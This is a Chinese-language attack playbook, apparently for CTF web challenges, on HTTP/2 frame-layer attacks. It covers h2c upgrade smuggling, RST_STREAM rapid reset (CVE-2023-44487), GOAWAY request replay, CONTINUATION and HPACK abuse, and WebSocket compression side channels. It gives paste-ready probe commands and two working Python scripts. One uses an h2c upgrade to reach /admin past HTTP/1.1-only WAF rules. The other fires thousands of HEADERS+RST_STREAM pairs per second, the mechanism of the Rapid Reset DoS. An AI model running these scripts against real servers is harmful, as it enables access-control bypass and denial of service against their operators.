---
title: HTTP/2 流层与帧层攻击：h2c 升级、RST_STREAM 洪水与 HPACK 滥用
categories: ["web"]
topics:
  - HTTP/2
  - h2c 升级
  - RST_STREAM
  - HPACK
  - 帧层解析差异
signals:
  - 目标同时监听 80/443 且前端只按 HTTP/1.1 解析
  - "响应中出现 server: nginx 且版本 < 1.25.3"
  - 400 响应后连接仍被复用
  - 客户端可直连后端（无 TLS 终止差异）
  - 站点启用了 WebSocket 且支持 permessage-deflate
load_when: 需要在 HTTP/2 层制造请求边界错误/资源耗尽，或前端只认 HTTP/1.1 而想借 h2c 升级把帧塞过去时使用。
---

> **适用版本**: HTTP/2 (RFC 9113 / 旧 RFC 7540)、h2c 升级、HPACK (RFC 7541)、permessage-deflate (RFC 7692)；nginx 1.9.5–1.25.2、Apache httpd < 2.4.58、Envoy < 1.28
> **最后更新**: 2026-12-06
> **覆盖**: h2c 升级走私、RST_STREAM 快速重置（CVE-2023-44487）与并发计数时机、GOAWAY 重试面、CONTINUATION 头块分片、HPACK 动态表与"压缩炸弹"辨伪、PRIORITY 资源耗尽、Trailer 注入、DATA/CL 边界不一致、WebSocket 压缩侧信道
> **边界**: H2→H1 降级走私与 CL/TE 冲突见 `web-http2-desync.md`；CL.TE 报文算术见 `web-request-smuggling-classic.md`

## 识别与 Triage

**第一信号清单**：

- 站点明明"只允许 HTTP/1.1 的安全规则"（如 WAF 只审 H1 报文），但 `curl --http2-prior-knowledge` 能直连成功。
- 后端是 nginx/Apache/Envoy 且版本落在已知 CVE 区间（见下表）。
- 报文提交后出现"连接被复用但响应错位"，或服务器对裸 HTTP/2 帧返回 400 后仍保持连接。
- 站点有 `/ws`、`/socket` 一类 WebSocket 端点且 `Sec-WebSocket-Extensions: permessage-deflate` 被接受。
- 前端把 `Upgrade: h2c` 原样透传，且 `Connection` 头没有被剥掉。

**可直接粘贴的探测命令**：

```bash
# 1) 直连 h2（prior knowledge，跳过 ALPN 协商）——能通说明后端本身吃 h2
curl -sI --http2-prior-knowledge http://T/ | head -2
curl -sI --http2 https://T/ | head -2

# 2) 看 ALPN 是否给 h2
openssl s_client -connect T:443 -servername T -alpn h2,h2c,http/1.1 </dev/null 2>/dev/null | grep -i alpn

# 3) h2c 升级是否被接受（101 就是接受）
printf 'GET / HTTP/1.1\r\nHost: T\r\nConnection: Upgrade, HTTP2-Settings\r\nUpgrade: h2c\r\nHTTP2-Settings: AAMAAABkAAQAAP__\r\n\r\n' | timeout 5 openssl s_client -quiet -connect T:80 2>/dev/null | head -3

# 4) 帧层合法性体检（可发现 CONTINUATION/SETTINGS 处理缺陷）
h2spec -h T -p 443 -t -o 2 http2   # 只看失败项

# 5) 用 nghttp2 观察 SETTINGS 与并发上限
nghttp -nv https://T/ 2>&1 | grep -iE 'SETTINGS_MAX_CONCURRENT_STREAMS|SETTINGS_HEADER_TABLE_SIZE|MAX_FRAME_SIZE'

# 6) 版本与已知 CVE 对照
curl -sI https://T/ | grep -i '^server'

# 7) WebSocket 扩展协商
curl -s -o /dev/null -D - "https://T/ws" -H 'Connection: Upgrade' -H 'Upgrade: websocket' -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' -H 'Sec-WebSocket-Extensions: permessage-deflate; client_max_window_bits' --max-time 3 | grep -i 'sec-websocket-extensions'
```

**现象→推断**

| 现象 | 推断 |
| --- | --- |
| `Upgrade: h2c` 返回 101 | 后端接受升级，前端若只审 H1 则帧可绕过规则 |
| 400 之后连接未关闭 | 后端对畸形帧宽容，可继续在同连接上试探 |
| `server: nginx/1.24.x` | 落在 CVE-2023-44487 区间（<1.25.3） |
| `nghttp` 显示 `MAX_CONCURRENT_STREAMS` 很大（如 1000） | RST_STREAM 洪水效果显著 |
| WebSocket 接受 `permessage-deflate` | 存在压缩侧信道（长度泄漏）面 |

## 核心知识点

### 1. h2c 升级：让只认 HTTP/1.1 的前端放过帧

h2c 是"在明文 HTTP/1.1 连接上升级到 HTTP/2"的机制。客户端先发一个普通 H1 请求：

```
GET / HTTP/1.1
Host: victim
Connection: Upgrade, HTTP2-Settings
Upgrade: h2c
HTTP2-Settings: <base64url(SETTINGS 帧 payload)>

```

后端回 `101 Switching Protocols` 后，同一连接改说 HTTP/2 帧。**关键点（RFC 7540 §3.2）**：`HTTP2-Settings` 的值是 SETTINGS 帧 payload 的 **base64url**（RFC 4648 §5，去掉尾部 `=`），并且必须与 `Upgrade: h2c` 一起通过 `Connection` 头点名，否则视作普通头。

攻击价值：前端 WAF/规则引擎往往只解析 H1 头部字段，对 101 之后的二进制帧无感（或只做长度转发）。于是"规则只允许 GET /public"之类限制可以在升级后失效——后续 100 个 stream 想请求什么就请求什么。这也是 h2c 在 CTF 里最常被用来"绕过只看 HTTP/1 的 ACL"的原因。

判据：`printf` 探针回 101 且之后能读到 SETTINGS 帧（`00 00 06 04 ...`）→ 可用。

### 2. RST_STREAM 快速重置：CVE-2023-44487

HTTP/2 允许客户端随时 `RST_STREAM(CANCEL)` 取消一个流。问题在于**服务端把"流已关闭"与"该流占用的处理资源已释放"绑定得太紧**：

```
client                                    server
HEADERS  (stream 1) ------------------->  分配 stream，开始处理
RST_STREAM CANCEL (stream 1) ---------->  立刻从"活跃流计数"里减 1
HEADERS  (stream 3) ------------------->  又分配到空位（MAX_CONCURRENT_STREAMS 没被真正限制）
RST_STREAM CANCEL (stream 3) ---------->  ...
（每秒可重复数万次）
```

`SETTINGS_MAX_CONCURRENT_STREAMS` 本意是限制**同时活跃**的流数。若实现在收到 RST 时立即把计数归还，而实际请求处理（DB 查询、上游连接）还在后台跑，攻击者就能用很小的带宽造出巨大的服务端并发——2023 年 8–10 月被在野用于大流量 DDoS。

版本区间（需按自家产品核对）：**nginx 1.9.5–1.25.2**（1.25.3 修复）、**Apache HTTP Server < 2.4.58**、Envoy 1.28 前后发布修复。常见缓解配置：`keepalive_requests` 调低、`http2_max_concurrent_streams`（nginx）调到 128 左右，并在上游对"短时间内大量 RST"的连接直接断开。

CTF 里的用法不是打 DDoS，而是**用洪水压出错误响应**：把某个 worker 打满后，观察错误页/限流页是否回显内部信息，或借"连接被强制关闭"制造响应错位。

### 3. GOAWAY 与连接复用：被重试的请求会做两次

`GOAWAY` 带 `last-stream-id`：服务端宣告"ID 大于该值的流没有处理，你换新连接重发"。这本身是优雅关闭，但引入了**请求重复**面：

- 客户端（或你写的脚本）在收到 GOAWAY 后重发 stream > last-stream-id 的请求；若服务端其实已经执行了其中一部分（"已处理但未计入 last-stream-id"的实现缺陷），就产生**重复副作用**。
- 反过来，若前端把 GOAWAY 当成"连接坏了"直接重试整批请求，攻击者可以让一个非幂等请求（如 `POST /redeem`）执行两次——这就是"单包竞态"的兄弟问题：不需要并发窗口，只需要一次成功的重复投递。

判据：观察 `nghttp -nv` 里的 `GOAWAY frame; last_stream_id=...`，并统计自己发出的 stream 总数与之差。

### 4. MAX_FRAME_SIZE 与 CONTINUATION：头块必须连续

`SETTINGS_MAX_FRAME_SIZE` 默认 16384，最大 16777215。一个头部块超出一帧时用 `CONTINUATION` 分片，协议要求**同一头块的所有 CONTINUATION 必须紧邻、中间不得插入任何其他帧**（否则 `PROTOCOL_ERROR`）。这条强约束正是实现差异的来源：

- 有的实现只检查第一个 CONTINUATION，中间插一个 `PING`/`SETTINGS` 也不报错 → 头块解析错位 → 等效于"头注入"。
- 有的实现对 `END_HEADERS` 缺失的头块提前使用，把半个头当成完整头处理。
- 帧长字段是 24 位，构造 `length=0` 的 CONTINUATION 会触发一部分实现的循环/内存问题（同类见 CVE-2019-9516，nginx 1.9.5–1.17.2 受影响）。

实测手法：`h2spec` 的 `http2/6.10/*`、`http2/4.3/*` 用例专门打这一类；自己写脚本时用 `nghttp2` 的帧构造能力比手拼字节可靠。

### 5. HPACK：动态表才是放大点，"Huffman 炸弹"是伪命题

HPACK 用**静态表 + 动态表 + Huffman 编码**压缩头部。常见三个误解：

| 误解 | 事实 |
| --- | --- |
| "Huffman 能把 1 字节膨胀成很多字节" | 不能。Huffman 编码最差情况是 8/5 = **1.6 倍**（全用 5 位码字），不存在"压缩炸弹" |
| "动态表越大越危险" | 危险的是**每条连接各自维护的动态表 + 头部列表上限**：`SETTINGS_HEADER_TABLE_SIZE` 默认 4096，`SETTINGS_MAX_HEADER_LIST_SIZE` 由对端声明；大量小头部重复插入会吃满内存（CVE-2019-9516 一类） |
| "发一个超大头就能打崩" | 多数实现会先按 `MAX_HEADER_LIST_SIZE` 拒绝；有效的是**多连接 × 多流 × 恰好卡在上限下**的组合 |

真正可控的杠杆：`header_table_size` 动态表尺寸更新（`0x20` 前缀的 dynamic table size update）、反复引用同一动态表项造成"引用放大"、以及超长头名（服务器要把头名转小写并做字符串比较，CPU 成本随长度线性上升）。

### 6. PRIORITY 依赖树：CVE-2019-9513

RFC 7540 的优先级是"依赖树 + 权重"。构造一棵**极深且频繁改动**的依赖树，会让服务端在每次重排时遍历大量节点：CPU 被打满，正常流饿死。CVE-2019-9513（"Priority Changes"）就是这一类，nginx 1.9.5–1.17.2 受影响（1.17.3/1.16.1 修复），同期还有 CVE-2019-9511（Small Window Updates，逼迫服务端反复发送小窗口更新）与 CVE-2019-9516（Zero-Length Headers，内存耗尽）。

**重要变化**：RFC 9113 已**废弃** HTTP/2 的 PRIORITY 帧与依赖树，替代方案是 RFC 9218 的 `priority` 头与 `PRIORITY_UPDATE` 帧（HTTP/3 同）。因此对 2022 年后的实现打优先级树基本无效，但**老版本仍会解析**，收到 PRIORITY 帧的老实现可能因此 400 或直接崩溃——这是判定服务端版本的侧信道。

### 7. Trailer 与 `TE: trailers`

HTTP/2 允许在 DATA 之后发 `HEADERS` 帧作为 trailer（`END_STREAM` 落在其上）。若前端把 H2 翻译成 H1 时把 trailer 拼成 `Trailer:` 头并附在报文尾部，而后端不认 trailer 语法，尾部字节就成了下一个请求的开头。

另外 `TE: trailers` 是 H2 里唯一允许出现的 `TE` 值（其他值应被拒）。把 `TE: chunked` 混进 H2 头部的实现（部分反向代理在降级时会加回）是 H2.TE 走私的入口——详见 `web-http2-desync.md`，本卡不展开。

### 8. `content-length` 与 DATA 帧边界不一致

HTTP/2 里 `content-length` 只是"声明"，真实长度由 DATA 帧决定。两者不一致时：

- 严格实现按 `content-length` 截断 → 多出的 DATA 字节被丢弃（相当于隐藏 channel）。
- 宽松实现按 DATA 帧实际长度处理 → 若前端又把它重编码成 H1 并写 `content-length`，就出现 CL 与真实字节数相差 N 的走私。
- `DATA` 帧的 **padding**（`PADDED` 标志 + `pad length`）能让"看起来长度一致"的两个报文实际字节数不同，用于绕过简单的长度校验。

### 9. permessage-deflate（RFC 7692）侧信道

WebSocket 的 `permessage-deflate` 允许对每条消息做 deflate 压缩。压缩比取决于明文与历史窗口，于是**响应长度泄漏明文内容**（BREACH 类攻击的 WS 版）：让受害者页面并发发送"带秘密的请求"和"带猜测的请求"，比较压缩后长度即可逐字节猜出 secret（CSRF token、会话内容）。

要利用必须满足：`client_no_context_takeover`/`server_no_context_takeover` 未启用（上下文跨消息保留），且你能控制同一连接的相邻消息。`client_max_window_bits` 越小，泄漏越弱。HTTP/2 上的 WebSocket（RFC 8441 `CONNECT` + `:protocol`）继承同样的问题。

## 攻击链与解题流程

### Step 1：判定后端是否真说 HTTP/2

**目的**：确认有没有帧层攻击面，而不是被前端降级成 H1。

**命令**：

```bash
curl -sI --http2 https://T/ | head -1
nghttp -nv https://T/ 2>&1 | head -20
```

**失败分支**：只有 `HTTP/1.1` → 试 `--http2-prior-knowledge` 直连后端端口（8000/8080/8443 常见）；仍不通则本卡不适用，转 `web-http2-desync.md`。

### Step 2：拿 h2c 升级绕规则

**目的**：让"只审 HTTP/1.1"的前端放过帧里的请求。

**命令**：

```bash
printf 'GET / HTTP/1.1\r\nHost: T\r\nConnection: Upgrade, HTTP2-Settings\r\nUpgrade: h2c\r\nHTTP2-Settings: AAMAAABkAAQAAP__\r\n\r\n' \
  | timeout 5 nc T 80 | xxd | head -5
```

**失败分支**：返回 400/426 → 前端剥了 `Upgrade` 或后端不开 h2c；改在 TLS 上做 ALPN 协商（`nghttp https://T/`），或放弃升级路线。

### Step 3：测并发计数时机（RST_STREAM）

**目的**：判断 RST 是否立即归还槽位——决定洪水是否有效。

**命令**：

```python
# 用 h2 库（pip install h2）发 N 个 HEADERS+RST，观察服务端是否持续接受新流
import h2.connection, h2.config, socket, time
c = h2.connection.H2Connection(h2.config.H2Configuration(client_side=True))
s = socket.create_connection(("T", 80))
c.initiate_connection(); s.sendall(c.data_to_send())
t0 = time.time(); ok = 0
for sid in range(1, 2000, 2):
    try:
        c.send_headers(sid, [(':method','GET'),(':path','/'),(':scheme','http'),(':authority','T')])
        c.reset_stream(sid)
        s.sendall(c.data_to_send())
        ok += 1
    except Exception:
        break
print(ok, "streams in", round(time.time()-t0, 2), "s")
```

**失败分支**：几百个 stream 后开始报 `Too many streams` 或服务端立刻 GOAWAY → 服务端按真实并发计费，洪水无效；转"重复投递"路线（Step 5）。

### Step 4：帧序破坏（CONTINUATION / 非法插入）

**目的**：诱发头块解析错位，看是否能注入额外的伪头。

**命令**：

```bash
h2spec -h T -p 443 -t -o 2 http2 2>&1 | grep -E '×|Expected|Actual' | head -20
```

**失败分支**：全绿 → 实现严格，跳过帧序路线，避免浪费时间；把精力放到 Step 5/6。

### Step 5：GOAWAY 重试造成重复执行

**目的**：让非幂等请求执行两次。

**命令**：

```bash
# 观察 GOAWAY 的 last_stream_id 与自己的 stream 数
nghttp -nv -m 200 https://T/api/redeem 2>&1 | grep -E 'GOAWAY|stream_id=' | tail -5
```

**失败分支**：服务端从不发 GOAWAY 或总在流开始前发 → 无重试面；改回并发窗口路线（见 `web-single-packet-race.md`）。

### Step 6：WebSocket 压缩侧信道

**目的**：用响应长度猜秘密（当题目不给直接回显时）。

**命令**：

```bash
curl -s -o /dev/null -D - "https://T/ws" \
  -H 'Connection: Upgrade' -H 'Upgrade: websocket' -H 'Sec-WebSocket-Version: 13' \
  -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' \
  -H 'Sec-WebSocket-Extensions: permessage-deflate; client_max_window_bits' --max-time 3 | head -8
```

**失败分支**：响应里 `Sec-WebSocket-Extensions` 含 `server_no_context_takeover` → 每消息重置上下文，长度泄漏极弱，放弃；转常规逻辑漏洞。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| h2c 升级绕 ACL | 前端只解析 H1，后端接受 `Upgrade: h2c` | 101 之后帧内容不受 H1 规则约束 |
| `--http2-prior-knowledge` 直连 | 后端端口对公网可达 | 跳过 ALPN/WAF 的协议识别 |
| RST_STREAM 洪水 | 并发计数在 RST 时立即归还 | nginx <1.25.3、Apache <2.4.58 |
| PRIORITY 树打满 CPU | 老实现（<1.17.3 / <2.4.58） | RFC 9113 后已废弃，仅作版本侧信道 |
| CONTINUATION 乱序插入 | 实现只校验首个 CONTINUATION | 造成头块错位 → 伪头注入 |
| Zero-length HEADERS | 实现未校验头块长度 | CVE-2019-9516 一类内存耗尽 |
| Trailer 拼进 H1 | 前端做 H2→H1 翻译 | 尾部字节变下个请求开头 |
| DATA padding 绕过长度校验 | 校验用"看起来的长度" | `PADDED` 帧的真实字节 ≠ CL |
| permessage-deflate 侧信道 | 未启用 no_context_takeover | 逐字节猜 secret，受窗口大小限制 |

## 工具与脚本模板

**依赖与版本**

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| nghttp2 (`nghttp`) | 1.58+ | 帧级观察、SETTINGS 读取、强制 h2 | `-nv` 打印全部帧 |
| h2spec | 2.6.0 | 协议一致性体检，定位实现偏差 | `-o 2` 只看失败 |
| Python `h2` | 4.x | 自写帧构造（CONTINUATION、RST、非法插入） | 比手拼字节可靠 |
| curl | 7.88+ | `--http2-prior-knowledge` / `--http2` | 判断 ALPN 与直连差异 |

### 脚本 1：h2c 升级 + 帧级请求走私探针

```python
#!/usr/bin/env python3
# 用法: python3 h2c_probe.py TARGET_HOST [PORT]
import base64, socket, sys, h2.connection, h2.config, h2.events

HOST = sys.argv[1]; PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 80
settings = h2.connection.H2Connection().local_settings if False else None

# 1) 用一个最小 SETTINGS payload 做 HTTP2-Settings 值（base64url，去尾 =）
raw_settings = b'\x00\x03\x00\x00\x00\x64'   # SETTINGS_MAX_CONCURRENT_STREAMS = 100
b64 = base64.urlsafe_b64encode(raw_settings).decode().rstrip('=')
print('HTTP2-Settings:', b64)

upgrade = (f"GET / HTTP/1.1\r\nHost: {HOST}\r\n"
           f"Connection: Upgrade, HTTP2-Settings\r\nUpgrade: h2c\r\n"
           f"HTTP2-Settings: {b64}\r\n\r\n").encode()
s = socket.create_connection((HOST, PORT), timeout=5)
s.sendall(upgrade); s.settimeout(3)
head = s.recv(4096)
print(head.split(b'\r\n')[0])
if b'101' not in head.split(b'\r\n')[0]:
    print('[!] no 101 -> h2c upgrade not accepted'); sys.exit(0)

# 2) 升级成功后改用 HTTP/2 帧：请求 WAF 本来不允许的路径
cfg = h2.config.H2Configuration(client_side=True, header_encoding='utf-8')
c = h2.connection.H2Connection(config=cfg)
c.initiate_connection()
s.sendall(c.data_to_send())
c.send_headers(1, [(':method','GET'),(':path','/admin'),(':scheme','http'),(':authority',HOST)])
s.sendall(c.data_to_send())

for _ in range(20):
    data = s.recv(65535)
    if not data: break
    for ev in c.receive_data(data):
        if hasattr(ev, 'headers'):
            print('stream', ev.stream_id, dict(ev.headers).get(':status'))
    s.sendall(c.data_to_send())
```

### 脚本 2：RST_STREAM 计数时机测量（不用于压测生产）

```python
#!/usr/bin/env python3
# 用法: python3 rst_meter.py TARGET_HOST 443
import socket, ssl, sys, time, h2.connection, h2.config, h2.exceptions

HOST, PORT = sys.argv[1], int(sys.argv[2] if len(sys.argv) > 2 else 443)
cfg = h2.config.H2Configuration(client_side=True, header_encoding='utf-8')
c = h2.connection.H2Connection(config=cfg)
raw = socket.create_connection((HOST, PORT), timeout=5)
s = ssl.create_default_context().wrap_socket(raw, server_hostname=HOST)
c.initiate_connection(); s.sendall(c.data_to_send())
s.settimeout(0.5)

sent = accepted = 0
t0 = time.time()
for sid in range(1, 4001, 2):
    try:
        c.send_headers(sid, [(':method','GET'),(':path','/'),(':scheme','https'),(':authority',HOST)])
        c.reset_stream(sid)                    # 立刻取消：服务端应释放槽位
        s.sendall(c.data_to_send()); sent += 1; accepted += 1
    except (h2.exceptions.ProtocolError, h2.exceptions.StreamClosedError):
        break
    if sent % 200 == 0:
        try:
            data = s.recv(65535)
            for ev in c.receive_data(data):
                if ev.__class__.__name__ == 'ConnectionTerminated':
                    print('GOAWAY after', sent, 'streams:', ev.error_code); raise SystemExit
        except socket.timeout:
            pass
print(f"accepted {accepted} RST streams in {time.time()-t0:.2f}s -> "
      f"{accepted/(time.time()-t0):.0f}/s")
```

判读：每秒能推上千个 RST 且服务端不 GOAWAY → 计数在 RST 时立即归还，洪水有效；几百个就被断 → 实现正确，别耗在这条路。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 Huffman 当"压缩炸弹" | 反复试也打不出膨胀 | 记住上限 1.6 倍；去测动态表内存 |
| 在支持 h2 的站点上做 H2 降级走私 | 前端根本不降级 | `curl --http2` 确认版本，必要时直连后端 |
| 以为 `SETTINGS_MAX_CONCURRENT_STREAMS` 就是硬上限 | RST 洪水无效或有效判反 | 用 `rst_meter.py` 实测可推流速率 |
| 在 RFC 9113 之后的实现上打 PRIORITY 树 | 无效果、被 400 | 先看 `nghttp -nv` 是否接受 PRIORITY 帧 |
| `HTTP2-Settings` 用标准 base64 | 升级被拒 | 必须 base64url（去 `=`），且 `Connection` 里点名 |
| 手拼帧长字段算错 24 位 | 服务端直接断连 | 用 `h2` 库构造，别手算 |
| 在 CONTINUATION 中间插帧却没检查实现 | 以为成功其实被静默忽略 | 对比响应里是否出现伪头 |
| 用 RST 洪水打生产/比赛他人靶机 | 被封/违反规则 | 只在自己的实例上做，或仅测速率上限 |
| 忽略 `permessage-deflate` 的 `no_context_takeover` | 长度无差异，误判不可利用 | 先看协商响应头里是否带 `server_no_context_takeover` |

## 进阶方向

- **h2c 升级 + 前端规则绕过**的系统化测绘：枚举前端会剥哪些头（`Upgrade`、`Connection`、`HTTP2-Settings`），得出"哪些代理允许升级"的可复用指纹。
- **CVE-2026-42926**（nginx `ngx_http_proxy_module` 中的 HTTP/2 请求注入，1.29.4–1.30.0 受影响）：说明"上游请求构造"这一层仍在出新洞，值得跟踪 nginx 公告页的每一条 `HTTP/2` 条目。
- **SETTINGS 协商指纹**：不同实现返回的 `MAX_CONCURRENT_STREAMS`/`MAX_FRAME_SIZE`/`HEADER_TABLE_SIZE` 组合可当设备指纹，用来在打之前判断后端栈。
- **HTTP/3 的对应面**：QPACK 取代 HPACK、`CANCEL_PUSH`/`STOP_SENDING` 取代 RST_STREAM 的部分语义，快速重置在 H3 上需要重新建模。
- **WebSocket over H2（RFC 8441）的压缩侧信道**：`CONNECT` + `:protocol=websocket` 在 h2 上复用连接，压缩上下文跨流保留，泄漏面比 H1 更大。

## 参考来源

1. nginx 安全公告列表（CVE-2026-42926 HTTP/2 请求注入、CVE-2019-9511/9513/9516、CVE-2018-16843/16844 的版本区间），https://nginx.org/en/security_advisories.html （访问于 2026-12-06）
2. RFC 9113, *HTTP/2*（流状态机、CONTINUATION 连续性要求、废弃 PRIORITY），https://www.rfc-editor.org/rfc/rfc9113.html （访问于 2026-12-06）
3. RFC 7540 §3.2, *Starting HTTP/2 for "http" URIs*（`HTTP2-Settings` 为 SETTINGS payload 的 base64url 编码），https://www.rfc-editor.org/rfc/rfc7540.html#section-3.2 （访问于 2026-12-06）
4. RFC 9218, *Extensible Prioritization Scheme for HTTP*（取代依赖树的 `priority` 头与 `PRIORITY_UPDATE`），https://www.rfc-editor.org/rfc/rfc9218.html （访问于 2026-12-06）
5. RFC 7692, *Compression Extensions for WebSocket*（permessage-deflate、`no_context_takeover`），https://www.rfc-editor.org/rfc/rfc7692.html （访问于 2026-12-06）
6. NVD, *CVE-2023-44487*（HTTP/2 Rapid Reset，2023 年 8–10 月被在野利用），https://nvd.nist.gov/vuln/detail/CVE-2023-44487 （访问于 2026-12-06）
7. RFC 8441, *Bootstrapping WebSockets with HTTP/2*（`CONNECT` + `:protocol`），https://www.rfc-editor.org/rfc/rfc8441.html （访问于 2026-12-06）
8. h2spec 仓库（协议一致性测试用例，`http2/4.3`、`http2/6.10` 覆盖帧层约束），https://github.com/summerwind/h2spec （访问于 2026-12-06）
9. nghttp2 文档（`nghttp -nv` 帧日志、`nghttpd` 调试服务器），https://nghttp2.org/documentation/ （访问于 2026-12-06）
